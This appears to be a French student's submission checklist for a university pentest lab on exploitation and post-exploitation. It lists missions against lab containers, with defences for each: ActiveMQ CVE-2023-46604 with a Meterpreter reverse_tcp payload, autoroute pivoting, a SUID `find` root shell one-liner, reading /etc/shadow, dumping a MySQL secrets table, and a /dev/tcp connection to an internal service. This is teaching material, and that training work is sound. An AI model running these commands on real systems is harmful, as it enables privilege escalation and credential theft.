# TP6 — Exploitation & post-exploitation · Notes de remise

## Ce qu'il faut rendre (Moodle)

Pour **une mission** : une capture du **moment clé**, le **résultat obtenu**, et une phrase qui
explique le mécanisme et sa défense. Une explication, pas un flag.

Le labo lui-même demande de rapporter 2 flags en checkpoint (base de données `corpdb.secrets` +
service de flag `172.24.0.6:8080`) — ce sont des preuves de passage, **ce n'est pas le rendu noté**.

## État du dossier

✅ **Labo fait en séance** — trace texte complète dans [`traces-session.txt`](traces-session.txt) :
session Meterpreter **root** sur `activemq` (172.23.0.10), session SSH `jump@internal`, escalade
SUID `find` → `euid=0(root)` + `/etc/shadow` lu, flag MySQL de `corpdb.secrets`
(`FLAG{deep_dive_db_access}`) et flag du service interne (`FLAG{lateral_movement_success}`).

⚠️ Mais le rendu Moodle exige une **capture d'écran** (pas un dump texte) : il te manque la capture
du moment clé. Le plus rapide à reproduire pour la capture : re-SSH en `jump` puis
`find / -perm -4000` + `find / -exec /bin/bash -p \; -quit` + `id`.

## Texte de remise prêt

→ [`remise-moodle.md`](remise-moodle.md) (M4 escalade SUID, appuyée sur ta trace réelle).

## Moments clés candidats, par mission

| Mission | Capture à viser | Défense à mentionner dans la phrase |
|---|---|---|
| M0 — service exposé | `nmap -sV -p61616 172.23.0.10` → **ActiveMQ 5.17.3** (+ CVE-2023-46604, statut KEV) | patch management, ne pas exposer le port |
| M1 — session | `getuid` → **root** dans la session Meterpreter (payload `cmd/linux/http/x64/meterpreter/reverse_tcp`) | patch / WAF en amont |
| M2 — pivot | scan via `autoroute` voyant 80/3306/8080 alors que le conteneur ne joint pas l'interne en direct | **segmentation**, deny par défaut entre zones |
| M3 — entrée interne | session SSH `jump` + `find / -perm -4000` → le SUID anormal (`find`) | creds forts, MFA, fail2ban |
| M4 — escalade | `id` → **`euid=0(root)`** via GTFOBins `find -exec`, ligne de `/etc/shadow` lue | audit des SUID, least privilege |
| M4 — base | flag en clair de `select * from corpdb.secrets` (module `mysql_sql`) | secrets chiffrés, accès restreint à la base |
| M5 — service de flag | `exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3` depuis le shell root → flag | segmentation (le service interne ne devrait pas être joignable) |

**Candidate idéale :** M4 (`id` affichant `euid=0(root)` après exploitation du SUID `find`) —
c'est la compétence centrale du jour : devenir root sur une machine où on est entré en simple utilisateur.

## Reste à faire

- [x] Labo réalisé — voir `traces-session.txt` (les 2 flags checkpoint sont dans la trace)
- [ ] **Capturer un moment clé en capture d'écran** (la trace texte ne suffit pas pour Moodle) :
      reproduire M4 (`id` → `euid=0(root)` après le SUID `find`) et/ou M5 (`exec 3<>/dev/tcp/…` → flag)
- [ ] Mission 6 : écrire une parade (en anglais) + un risque résiduel pour chacune des 4 marches
      (service exposé, pivot dual-homed, SSH faible, SUID) — trame dans `remise-moodle.md`
- [ ] *(Compétition)* Portail `172.24.0.4` via **SOCKS proxy** (pas la route autoroute du tronc) : titre + table employés
- [ ] *(Bonus)* `nuclei` sur 8161/61616 et comparaison avec le travail à la main

👉 Séquence exacte pour reproduire M4/M5 en 5 min chez toi : voir
[`../REPRENDRE-CAPTURES.md`](../REPRENDRE-CAPTURES.md) (section TP6).
